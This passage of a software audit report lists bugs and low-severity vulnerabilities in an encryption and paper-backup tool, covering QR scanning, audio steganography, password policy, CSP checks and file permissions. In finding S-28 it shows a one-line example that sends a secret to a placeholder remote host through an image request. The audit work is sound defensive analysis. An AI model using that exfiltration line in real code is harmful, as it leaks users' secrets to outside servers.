handleTextSecretChange applies MAX_TEXT_ARMOR_CHARS (64 * 1024 UTF-16 units) to the raw pasted/scanned text before it checks looksLikePaperPart. Paper-part text is ~1.42x the container (base64 plus ~59 chars of per-part metadata), larger than the armor the cap was sized for. 66 full version-25 parts are 66 x 995 = 65,670 characters, over the cap, for a container of only ~46 KB, while the design treats up to 300 symbols (~200 kB) as a printable backup (preparePaperParts: tooLarge only above 300) and keym2.py split allows up to 9999. The same function is the sink for handleQrImageFiles (photos and the live camera), so scanning that many symbols ends in the same refusal. The message then says 'decrypt the .keym file itself in File mode', which a person holding only paper cannot do, and the scan toast says 'It is not a complete backup yet. The note under the box says what is missing.'

**How it plays out**

Someone splits a 60 kB file-mode container with keym2.py split (86 parts) and prints the QR codes. Years later the heir scans all 86 with the camera or pastes parts.txt into Decrypt: refused as 'N KB of text ... accepted up to 64 KB', nothing reassembled. Recovery is still possible with keym2.py join, or by saving the lines to a file and opening it in File mode (containerFromTextFile has no such cap), but the app does not say so. The app's own paper vault only prints text-mode containers (<= 32 KiB plaintext, ~47 parts), which stay under the cap, so this needs a CLI-split or otherwise larger set.

**Suggested fix**

Check looksLikePaperPart before the armor cap and give parts their own, larger bound (e.g. sized to the 300-symbol limit), or route an over-cap part set to the same reassembler File mode uses; at minimum make the message name the File-mode/keym2.py join route.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-16

**Any non-Keymaker QR code in a scan is fed into the container box and fails or mislabels the whole scan**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:1836`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

handleQrImageFiles sends every scanned string that is not a share into `rest` and joins it with newlines for handleTextSecretChange. cameraProgress ignores unrecognised codes when deciding the scan is complete, but they are still handed over. If the foreign string is not first, decodePaperPartsAny throws 'Not a v2 paper part: ...' and a complete, valid set is refused. If it is first, looksLikePaperPart (first line only) is false, the whole blob is stored as the 'encrypted text', handleTextSecretChange returns true, and the toast says 'The encrypted text is in the box below. Type the password to open it' for text that is not a container. Relatedly, cameraProgress counts a part by its claimed index without range-checking it against total (camera-progress.ts:62), so indices outside 1..total can make the scan report complete and close early.

**How it plays out**

While the heir holds the sheet up to a laptop camera, an unrelated QR (a label, another document on the desk, a phone screen) is in view for one frame. After all symbols are read the dialog closes and the scan is rejected as not a paper part, or the box holds junk and the person is told to type the password, which then fails. The valid symbols were all read; the person has to work out that one stray code spoiled the set.

**Suggested fix**

In handleQrImageFiles, when any scanned string is a paper part, keep only strings that are parts (or keym2: armor) and tell the user how many other codes were ignored; in cameraProgress ignore parts whose index is outside 1..total.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-17

**A second QR scan replaces the paper parts already in the Decrypt box instead of adding to them**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:1856`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

handleQrImageFiles splits scanned codes into shares and everything else. Shares are merged with what is already in the shares box (mergeScannedShares(shareInput, shares)), but container text is written with `handleTextSecretChange(rest.join("\n"))`, which replaces textSecret outright. When the first scan held only some of a multi-part paper backup, handleTextSecretChange keeps those parts in the box with the notice "Every one of the N parts is needed, scan them all into this box, one per line" (lines 1218-1224) or "Missing part ...". Following that instruction with a second scan (another photo, or reopening the camera, which also routes through this function via encryptor-tool.tsx 365) discards the parts from the first scan, so the set can never complete across scans. The camera path has the same shape when the person presses "Use what was read" early and reopens the scanner for the rest.

**How it plays out**

Heir with a four-page paper backup photographs pages 1-2, chooses those photos, and is told parts 3 and 4 are missing. They photograph pages 3-4 and choose those. The box now holds only parts 3 and 4 and the notice says parts 1 and 2 are missing. Repeating alternates between the two messages. Nothing is lost and selecting all the photos at once works, but nothing on the page says that, and the notice's wording points the other way. This is a recovery-path dead end for the least technical user, not data loss.

**Suggested fix**

When the box already holds paper parts and the new scan is also paper parts, join the existing lines with the new ones (de-duplicated, as the same-scan path already does with a Set) before handing them to handleTextSecretChange. Cover it with a test that scans a two-part backup one image at a time.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-18

**QR decode drops a second code in the same photo when the first covers 25% or more of the picture**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/lib/qr-decode.ts:362`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

In decodeAllQrImage's jsqr fallback, when the first whole-frame read returns a code whose quad area is at least LONE_CODE_FRACTION (0.25) of the image, the function adds that one code and breaks without masking and searching further ('Nothing else fits'). Two codes side by side can each cover more than a quarter of a tightly framed photo. This is precisely the layout the app prints for 'strips that carry the backup': a share QR and the backup QR, both 30 mm, 8pt apart (paper-vault.tsx pv-strip-body), with the strip note telling the holder to 'scan both codes'. A photo framed on the two codes (about 63 x 47 mm at 4:3) puts each at ~30% of the frame. BarcodeDetector is used first where it exists, so this affects browsers without it (Firefox, Safari, desktop Chrome on Windows/Linux). The same applies to two 46 mm container symbols photographed close up.

**How it plays out**

A strip holder on Firefox or iOS Safari photographs their strip's two codes close up and chooses the photo. Only one code is returned: either the share lands in the shares box and the toast says the encrypted backup 'goes in the box above: scan or paste it too', or the container loads and the share is silently absent. No error says a second code was in the photo. Recoverable by cropping/re-photographing, but the person has no hint that this is what happened.

**Suggested fix**

Raise the lone-code threshold to something two codes cannot both reach (> 0.5), or always mask the first code and run one more findAndMask pass before returning.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-19

**A corrupt single-part paper backup gets a "part 1 of 1" message that hides the real diagnosis**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:1222`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

In handleTextSecretChange's paper-part branch, when decodePaperPartsAny throws and exactly one line was pasted, the catch replaces the decoder's message with a fixed 'That is part i of n ... every one of the n parts is needed' sentence whenever describePaperPart() can parse the line's i/n. describePaperPart only runs the shape regex, so it succeeds for a well-formed 1/1 part whose checksum, fingerprint, declared length or base64 length is wrong. A 1/1 set is complete by definition, and it is the common case (any container up to 702 bytes, i.e. most seed-phrase backups, and every 'backup on the strip'). The decoder's actual message ('Part 1 looks corrupted: the part checksum does not match', 'does not match its fingerprint', 'A part is truncated', 'one character short') is thrown away. The same applies to a lone i/n line with i > n or n = 0.

**How it plays out**

An heir types or pastes the single KMPART2:1/1 line from a keym2.py split file with one character wrong inside the slice. The app answers: 'That is part 1 of 1 of a paper backup. Every one of the 1 parts is needed - scan them all into this box, one per line.' There is nothing else to scan; the person is never told the part is damaged, which is exactly the diagnosis section 7.3 added KMPART2 to give. The existing browser test only covers a 3-part set.

**Suggested fix**

Use the 'part i of n' sentence only when the decoder's failure is the missing-parts one (e.g. part.total > 1 and the single part passes inspectPaperPartV2's checksum); otherwise show (e as Error).message. Add a 1/1 corrupt-part browser test.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-20

**Printed sheet says to rehearse "with the strips, not the password" even when the strips need the password**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/paper-vault.tsx:369`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The Rehearsal box's sentence is conditioned only on hasStrips: `{hasStrips ? <>, with the strips, not the password</> : null}`. Every other strip sentence on the sheet branches on sharesNeedPassword, and the prop's own doc comment says every sentence about what strips do must, 'or the paper tells an heir the wrong procedure'. For a password-and-strips backup the strips cannot open anything without the password, so the printed instruction describes a rehearsal that will always fail.

**How it plays out**

Owner seals a backup whose share set requires the password as well, prints the paper vault, and follows the Rehearsal box: tries to open it with the strips and no password. It fails. The cover of the same sheet says 'If it fails, the password or a strip is wrong, not the squares', so the owner concludes the strips are bad, or leaves the backup un-rehearsed. The contradiction is in ink for the life of the sheet.

**Suggested fix**

Branch on sharesNeedPassword: 'with the strips and the password' for a 4.8 set. Add the case to the paper-vault browser spec.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-21

**Backup symbol on self-contained strips prints at 30 mm, a module size the format document rejects as too fine**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/app/globals.css:801`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

Section 7.3 'Symbol size' moved the paper vault from version 40 to version 25 because a 0.254 mm module at 46 mm 'a phone camera has to hold focus close to the page to resolve', and a fold, toner streak or photocopy can erase a module; version 25 at 46 mm is 0.38 mm. The strip print rule sets every SVG in .pv-strip-body, including the stripBackupPart symbol, to 30 mm. That symbol is one full paper part, up to version 25 (117 modules + 2x2 quiet zone = 121), so at 30 mm a module is 30/121 = 0.248 mm, slightly smaller than the size the project measured as unreliable. In this mode the strips are by design the holders' only copy of the backup ('no sheet and no file').

**How it plays out**

Owner enables 'Put the whole backup on every strip' for a container near the 702-byte one-symbol limit, hands out strips and keeps no sheet. Years later the holders' folded or photocopied strips have a share QR that reads (small, low version) and a backup QR at 0.25 mm modules that does not; if enough backup symbols are unreadable the backup is unrecoverable even though the shares are intact. Smaller containers produce lower versions and coarser modules, so this bites only near the limit.

**Suggested fix**

Print the strip's backup symbol at 46 mm (it has its own figure), or only offer strip-carried backups when the part fits a symbol version that keeps >= 0.38 mm modules at 30 mm (about version 15), and state the bound in section 7.3.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-22

**Audio carrier picker has no stale guard, so a slow earlier decode overwrites the carrier under the later file's name**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/audio-stego-tool.tsx:248`
- Demonstrated by running code. no, code reading only
- Reported by 2 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

onCarrierChange (lines 229-259) bumps opSeqRef at entry and sets carrierName immediately, but after `await decodeCarrier(file)` it calls setCarrierPcm(pcm) / setCarrierError(...) / setBusy(false) without checking that it is still the latest selection. The carrier picker button (lines 461-464) is not disabled while busy, so a second file can be chosen during the first decode. If the first decode (async Web Audio decodeAudioData for an MP3/FLAC/Ogg) resolves after the second (a WAV, parsed synchronously right after file.arrayBuffer()), the first file's PCM or error replaces the second's, while carrierName and the caption show the second file. The first decode's `finally` also clears `busy` regardless of the other decode. runHide and runReveal both use the generation guard; this path is the one that does not.

**How it plays out**

Reveal: the user picks the wrong file (a long MP3), then immediately picks the correct keymaker-audio.wav. The WAV parses first; a few seconds later the MP3 decode resolves and replaces carrierPcm. The UI shows "keymaker-audio.wav", and Reveal reports "No hidden data, No hidden Keymaker data was found in this audio file" for a perfectly good backup. Hide: the same order embeds the secret in the other track (still decryptable, wrong cover audio). If the first decode fails late, its error is shown under the second file's name while carrierPcm is the second file's.

**Suggested fix**

Capture `const opId = ++opSeqRef.current` in onCarrierChange and drop the result, the error and the setBusy(false) when `opSeqRef.current !== opId` after the await. Optionally disable the picker while busy. Add a browser test that picks a slow-decoding file then a WAV, with a negative control.

**Prior record**

docs/reports/REVIEW-2026-10-22.md line 9 mentions a merged "audio carrier" duplicate pair, but I could not match it to this race: a grep of docs/ for onCarrierChange, "carrier picker" and similar phrasing found nothing. Treat as not previously recorded.

### S-23

**Audio reveal reports a lossless non-WAV copy of a carrier as holding nothing**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/audio-stego-tool.tsx:93`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

docs/FORMAT-AUDIO-STEGO.md section 1 (lines 125-149) says a reader recognises MP3/AAC/Ogg/FLAC/M4A/AIFF/RF64/WebM/AMR by leading bytes and says what the file is: a lossy copy has lost the data, a lossless one still has it once converted back to 16-bit WAV at its own rate. reference/keym2.py does this (lines 3412-3414), but the app has no such recognition (no `fLaC`/`OggS`/`RF64` anywhere under src/). decodeCarrier sends every non-RIFF file to decodeToPcm16, which uses `new AudioContext()` at the device rate; decodeAudioData resamples to that rate, which destroys the LSB payload (the module's own comments at audio-stego.ts:144-147 and 173-174 say so). extractContainer then fails the magic check and runReveal shows the title "No hidden data". The same path is used for both Pack and Unpack; only Unpack is affected.

**How it plays out**

A user archives keymaker-audio.wav (44.1 kHz) as FLAC, or a tool converts it. Years later they open the FLAC in the Audio tab on a 48 kHz device. The app says "No hidden Keymaker data was found in this audio file", so they conclude the backup never held the secret, although the payload is intact and recoverable by converting back to WAV. The outcome depends on the device's output rate: the same FLAC opens on a 44.1 kHz device. RF64/RIFX WAV variants also fall to Web Audio instead of getting the spec's "WAV variant this reader does not take" message.

**Suggested fix**

On the Unpack path, classify the leading bytes per the section 1 table before decoding, and refuse non-WAV input with the spec's two messages (lossy: data is gone; lossless: convert back to 16-bit WAV at its own rate, no resampling). Never route Unpack through Web Audio. Restrict the Unpack file input accordingly.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-24

**Audio pack path leaves the plaintext secret buffer un-erased and a chosen secret file does not arm the inactivity lock**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/audio-stego-tool.tsx:293`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

runHide builds `secretBytes` (the UTF-8 secret text or the whole secret file) at lines 284-287, then hands encryptViaWorker a copy (`secretBytes.slice().buffer`, line 293). The original `secretBytes` is zeroed only on the stale branch (line 289). On success, on the carrier-too-small return (306-316) and on the error path, the plaintext buffer is left to the garbage collector, while the component takes care to zero the ciphertext container (lines 299, 307) and the recovered bytes (line 158). The extra copy is unnecessary because secretBytes is already an exact-length owned buffer. Separately, `hasSecretsOnScreen` (lines 188-189) omits `secretFile !== null`, so with only a secret file chosen the five-minute inactivity wipe never starts, although the comment at 184-186 says a chosen secret is wiped.

**How it plays out**

After packing a seed phrase into audio, an unzeroed plaintext copy of the secret stays in the page heap until collection, visible to a heap or memory dump of the still-open tab. The tab's own wipe and auto-lock cannot reach it. With only a secret file selected and no password typed, the selection persists indefinitely on an unattended page (a File handle, not bytes, so the exposure is small).

**Suggested fix**

Pass `secretBytes.buffer` directly (it is exact-length and owned), or zero `secretBytes` in a `finally`. Add `secretFile !== null` to hasSecretsOnScreen.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-25

**Dice roll log is not covered by the idle lock or Wipe now when the main form is empty**

- Kind. vulnerability
- Severity. low
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:1505`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

`hasSecretsToLock` (1505-1541) arms the five-minute idle lock and, via `hasSecretsOnScreen` (1548), decides whether "Wipe now" is rendered and listed in the command bar (4012). It only looks at this hook's own state.

The dice tool's `rollLog` / `manualRolls` are local state in dice-entropy-tool.tsx:51-52. They are cleared only by a `wipeGeneration` change (the main form's clear), by `visibilitychange` to hidden, or by `pagehide`. The comment at dice-entropy-tool.tsx:56-62 calls the roll log "a wallet's entropy in the clear" and says it "now clears on the same three occasions the main form does".

But with nothing in the main form, which is the normal state while rolling dice on the Tools tab, `hasSecretsToLock` is false. No interval is created and `wipeGeneration` never moves. The rolls then stay on a visible, unattended tab indefinitely, with no Wipe now control offered. The audio tool has its own idle timer (audio-stego-tool.tsx:184-207); the dice tool has none.

**How it plays out**

1. Open Tools and enter 99 dice rolls to derive a seed or passphrase.
2. Walk away with the tab visible (café, office).
3. No lock fires after five minutes or ever, and there is no Wipe now button.

Anyone at the screen can read the roll log, which is the full entropy of whatever secret was derived from it.

**Suggested fix**

Give the dice tool its own idle timer as the audio tool has, or lift a "dice has rolls" flag into the hook and include it in `hasSecretsToLock` / `hasSecretsOnScreen` so the lock arms and Wipe now is offered.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-26

**Seed grid silently discards words beyond 24 on paste and then reports a matching checksum**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/seed-grid.tsx:251`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

distribute() (called from handlePaste and from handleInput when the value contains whitespace) grows the grid to at most 24 cells and writes only parts.slice(0, nextCount - i); the rest is dropped with no status message. Pasting into a cell other than the first makes it worse: a 24-word paste into cell 3 keeps only words 1-22 of the paste. Because the remaining cells are all list words, the status line can read 'Checksum matches, a valid 24-word phrase' (or a plain mismatch warning that does not mention the truncation) and the Encrypt button is enabled.

**How it plays out**

A user pastes a 24-word phrase plus a 25th word (a BIP-39 passphrase that happens to be a list word, or a 25-word phrase from another scheme that reuses the list) into cell 1. The grid shows 24 valid cells and a green checksum line; the 25th word is not sealed and nothing says so. Alternatively a user pastes a full phrase into the wrong cell and the tail is dropped; the checksum line then most likely says 'one of them is probably wrong', which points at a typo, not at missing words, and sealing is still allowed.

**Suggested fix**

When needed > 24 (or parts are dropped for any reason), surface it in the status line with danger tone, e.g. 'N pasted words did not fit and were not kept', and hold the Encrypt button until the user acknowledges or edits.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-27

**Password blocklist misses separator and length variants of its own numeric entries**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/lib/password-policy.ts:107`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

isBlocklisted compares the normalized string and then a letters-only reduction. For a password with no letters the reduction is empty and the function returns false at line 107, so numeric entries ('1234567890123456', '12345678901234567890') are matched only in their exact form. The header (lines 25-27) says spaced, capitalised and suffixed variants are refused; that holds for the word entries only. The policy is advisory and UI-only by design, so the impact is limited to a weak password being shown as meeting the minimum on both the Encrypt tab and the Audio tab.

**How it plays out**

'1234567890123456' is refused, but '1234-5678-9012-3456', '1234 5678 9012 3456', '12345678901234567' and '1234567812345678' all pass meetsPasswordPolicy (length at least 16, at least 5 distinct characters, not in the list) and the container is sealed behind a password at the top of any cracking list, facing unlimited offline guessing.

**Suggested fix**

Add an alphanumeric-only reduction (strip everything except a-z and 0-9) and compare it against the same reduction of each entry, and reject all-digit strings that are simple ascending, descending or repeated runs.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-28

**Sealed verdict and its build gate ignore fetch directives that override default-src**

- Kind. vulnerability
- Severity. low
- Status. New
- Location. `src/lib/seal-verdict.ts:51`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

isSealed() returns true when default-src, connect-src and form-action are each exactly 'none'. default-src is only a fallback: any more specific fetch directive in the same policy (img-src, media-src, frame-src, font-src, style-src, object-src, worker-src, script-src) replaces it. The verdict never looks at them, yet SEALED_CLAIM.text (line 72-73) asserts the page 'cannot ... load anything from another server'. The build gate scripts/csp-egress-gate.mjs:17 checks the same three names and apply-csp-hashes.mjs allow-lists only script-src, so nothing at build time catches it either. Separately, readCsp() (sealed-status.tsx:55-59) takes the first meta[http-equiv] anywhere in the document without checking it is in <head>, where alone the browser enforces it.

**How it plays out**

A later change adds, say, `img-src 'self' data: https:` (remote icon, QR preview) or `frame-src https:` to the meta policy in src/app/layout.tsx:105. The build passes, the footer dot is green 'sealed', and the panel states nothing can be loaded from another server, while `new Image().src='https://x/?'+secret` is now a working exfiltration channel for any injected or dependency code. The panel exists precisely so a user can trust the claim without reading the policy.

**Suggested fix**

In both isSealed and egressViolations, additionally require every other fetch directive present in the policy to contain no source other than 'none', 'self', data:/blob: (as currently shipped) and hashes/'wasm-unsafe-eval' for script-src; treat any scheme, host or * as not sealed. Show those directives in the panel too. Have readCsp require the meta to be a child of document.head.

**Prior record**

Not recorded as a gap. docs/HOW-IT-WORKS.md ("What the CSP does not do") and seal-verdict.ts:60-65 disclose the same-origin img-src 'self' channel only; docs/AUDIT-BRIEF.md:140 describes the three-directive gate as the claim's evidence without noting that overriding fetch directives are unchecked.

### S-29

**Decrypt-side inspector labels a key-file slot as plain "Passphrase"**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/components/container-inspector.tsx:270`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

parseKeym2Slot returns keyFileUsed from the slot flag (keym-v2.ts:667), which sits in the slot prefix the pane already reads. parsePeek never consults it: lines 258-282 emit 'Passphrase' / 'Password and shares' for every passphrase-type slot. The encrypt-side plan rows do distinguish ('Passphrase + key file', lines 574-576, 590-592), and the pane's own empty-state text promises it shows 'every way in that its slot table holds'. inspectKeym2 (the 'Format:' line) does not report it either; the only place the UI mentions a key file is after a successful open (use-encryptor-state.ts:3042). A password-only attempt on such a container fails with the generic indistinguishable error.

**How it plays out**

An heir or the owner years later loads a container sealed with password + key file. The pane says '1 slot · Passphrase · Argon2id'. They type the correct password repeatedly, get 'Decryption failed', and conclude the password is forgotten or the file is corrupt, when the header states outright that a key file is part of the secret. For a recovery tool this is the difference between finding the second factor and abandoning the backup.

**Suggested fix**

Use slot.keyFileUsed in parsePeek: label 'Passphrase + key file' (and 'Password + key file and shares' for the combined type), with the note that the flag is read from the file. Consider surfacing the same in inspectKeym2's label so the unlock form can prompt for the key file.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-30

**Offline, any uncached in-scope link returns the home page with status 200**

- Kind. bug
- Severity. low
- Status. New
- Location. `public/sw.js:266`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

When the network fetch fails, the navigation fallback is `cached || ownMatch(`${BASE}/`)`: any navigation without an exact cache entry is answered with the home page HTML. src/app/verify/page.tsx:182 links to `${BASE}/SHA256SUMS.sigstore`, which is not in APP_SHELL (only `SHA256SUMS` is, line 96). The same class of bug was fixed once for verify.html itself (comment at sw.js:60-64).

**How it plays out**

A user offline on the precached verify page clicks 'Sigstore bundle'. The browser shows or saves the Keymaker home page under the name SHA256SUMS.sigstore. Feeding that to cosign fails closed, so this cannot produce a false 'verified'; the cost is a confusing failure in the verification procedure and a wrong file under a trusted-looking name.

**Suggested fix**

Limit the shell fallback to the app's real routes (`${BASE}/`, `${BASE}/index.html`) and return a clear offline error response for everything else. If the bundle should be available offline, add it to APP_SHELL and to PRODUCED_LATER in apply-build-id.mjs, since the sign job writes it after the build.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-31

**PQ signing runbook trial 2.2 cannot pass as written**

- Kind. bug
- Severity. low
- Status. New
- Location. `docs/PQ-SIGNING-RUNBOOK.md:132`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

Step 2.2 tells the owner to sign a throwaway file with a throwaway key and then verify it "with the OpenSSL verify form from 3.8 and with the project verifier. Both must accept." The project verifier's CLI requires --statement, --tag, --manifest and --tarball (verify-pq-signature.mjs line 635), and after the signature passes it parses the signed bytes as a release statement (lines 515-523) and compares tag, repository and both hashes. A signature over an arbitrary file exits 1 at step 4. The runbook also says not to improvise and that a disagreement between the two verifiers is a defect and a stop (3.8 step 4, 4.3 step 4).

**How it plays out**

During the pre-ceremony trial the owner signs any non-statement file. OpenSSL accepts and the project verifier rejects with "the signed bytes are not a valid release statement". Read against the runbook's own rule, that is an unexplained disagreement between the two implementations, which blocks the ceremony or pushes the owner to improvise the trial on the air-gapped machine.

**Suggested fix**

Have the trial build a real statement with pq-statement.mjs over throwaway manifest and tarball files, sign that, and run the verifier with --no-sigstore, the throwaway key's fingerprint and the matching --tag. State the expected exit status for the altered-byte case.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-32

**keym2.py split turns any file into paper-backup parts without checking it is a container**

- Kind. vulnerability
- Severity. low
- Status. New
- Location. `reference/keym2.py:7068`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

`split` is in CONTAINER_COMMANDS, so its input goes through unwrap_container, which returns unknown bytes unchanged (line 6789). The split branch then calls encode_parts_v2/encode_parts directly on those bytes. Nothing calls parse_container, unlike `embed`, which validates through check_selfextract_policy. A plaintext file is therefore emitted as KMPART2 lines with a fingerprint, length and checksum, exit 0, no warning. The parts are plain base64 of the input.

**How it plays out**

A user who mixes up the steps (or passes the wrong filename) runs `keym2.py split --in seed.txt`, prints the KMPART2 symbols and stores them as their encrypted paper backup. Anyone who scans one sheet reads the seed phrase with `keym2.py join` or any base64 decoder. The output looks exactly like a real paper part.

**Suggested fix**

In the split branch, run parse_container (and _chunk_layout) on the unwrapped bytes before encoding, and refuse with "this is not a KEYM container; encrypt it first" otherwise. If v1 containers must stay splittable, accept the v1 magic and version explicitly rather than accepting everything.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-33

**decrypt --out narrows an existing file to 0600 but a reader that already has it open still sees the plaintext**

- Kind. vulnerability
- Severity. low
- Status. New
- Location. `reference/keym2.py:6601`
- Demonstrated by running code. yes
- Reported by 2 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

open_private opens an existing regular file owned by the user, fchmods it to 0600 and truncates it in place. Narrowing the mode does not revoke descriptors opened while the file was world-readable, and the plaintext is written into the same inode. The function's stated goal is that the output is never readable by another account on a shared machine; that does not hold when the target already existed with a wider mode.

**How it plays out**

Shared machine. The victim's --out path already exists as a 0644 file they own (created by `touch`, an editor, or an older tool that wrote at the umask default). Another local account opens it read-only and waits. The victim runs `decrypt --out recovered.txt`; the other account reads the seed through its existing descriptor. Requires the pre-existing readable file and a waiting local attacker.

**Suggested fix**

Never reuse the existing inode for output: create a new 0600 file with O_CREAT|O_EXCL (a temporary name in the same directory) and os.replace it over the target after the write completes. That also fixes the truncation problem in the --out == --in finding.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-34

**RECOVERY.md tells the heir to put recovery shares in a plain text file without restricting its permissions**

- Kind. vulnerability
- Severity. low
- Status. New
- Location. `docs/RECOVERY.md:207`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The share-based recovery procedure says: 'Put the code from each strip ... into a plain text file, one per line, then: python3 keym2.py decrypt --in backup.keym --shares-from shares.txt --out recovered.txt'. A file made by an editor or shell redirect is created at the umask, 0644 on a stock Linux/macOS account, and it then holds a full threshold of KMSHARE strings -- which, per the tool's own add-shares banner, means 'Anyone holding K of them needs nothing else'. The script goes to lengths to write `--out` at 0600 and to warn about `--share` on argv ('Prefer --shares-from with a file only you can read'), but the printed procedure never says to make shares.txt owner-only or to delete it afterwards, and keym2.py does not check the mode of the --shares-from file (reference/keym2.py:7232 just opens it). The plaintext is protected on disk while the key material that reproduces it is left world-readable beside it.

**How it plays out**

Heir on a shared or multi-user machine follows the printed card: types the strips into shares.txt (0644), decrypts. Any other local account that can traverse the directory reads shares.txt and the container (backup.keym is not secret and often equally readable) and decrypts the backup itself, now or later, since the file is never removed.

**Suggested fix**

In RECOVERY.md, create the file safely (e.g. `(umask 077; cat > shares.txt)` or `chmod 600 shares.txt` before pasting) and tell the reader to delete it after a successful decrypt; have keym2.py print a warning (like the argv one) when the --shares-from file is group/other readable.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-35

**Password NFC normalisation depends on the runtime's Unicode version, so app and reference can derive different keys**

- Kind. bug
- Severity. low
- Status. New
- Location. `src/lib/keym-v2.ts:858`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The KDF input is LP(ctx)||LP(NFC_UTF8(password))||LP(keyfile digest). TypeScript computes it with `textEncoder.encode(password.normalize("NFC"))` (keym-v2.ts:858, buildKdfInput), Python with `unicodedata.normalize("NFC", password).encode("utf-8")` (reference/keym2.py:999, build_kdf_input), and the self-extracting page with `password.normalize('NFC')` (src/lib/keym-v2-selfextract.ts:386). Each delegates to whatever Unicode database its runtime ships; the spec pins no Unicode version. NFC stability only guarantees that already-assigned strings keep their normal form; a sequence whose composition was added in a later Unicode version composes on a newer runtime and stays decomposed on an older one. In this container Node uses Unicode 17.0 (ICU 78.3) and Python 3.13 uses unidata 15.1.0. Unicode 16 added canonical compositions in Kirat Rai, Todhri, Tulu-Tigalari and Gurung Khema (20 composed code points found by sweep). For a password containing such a sequence the two implementations feed different bytes into the KDF, derive different slot keys, and the reader reports a plain wrong-password failure. The same split exists between two browsers (or the same browser years apart vs. an archived self-extract page run on an old engine) and between Python versions. The repo's differential suites pass because they do not use post-15.1 composing sequences.

**How it plays out**

Not an attacker-driven break; it is a silent loss-of-access path in the recovery tool. A user whose passphrase contains, for example, Kirat Rai U+16D67 U+16D67 (or Todhri U+105D2 U+0307) encrypts in a current browser. Later they follow docs/RECOVERY.md with keym2.py on a Python whose unicodedata predates Unicode 16 (3.13 and earlier), type the identical passphrase, and get 'decryption failed' with no hint that normalisation is the cause. The reverse direction (written by keym2.py, opened in the app) fails the same way. Affected inputs are limited to scripts/sequences added to the composition tables after the older runtime's Unicode version, so real-world exposure is narrow, which is why this is rated low rather than medium.

**Suggested fix**

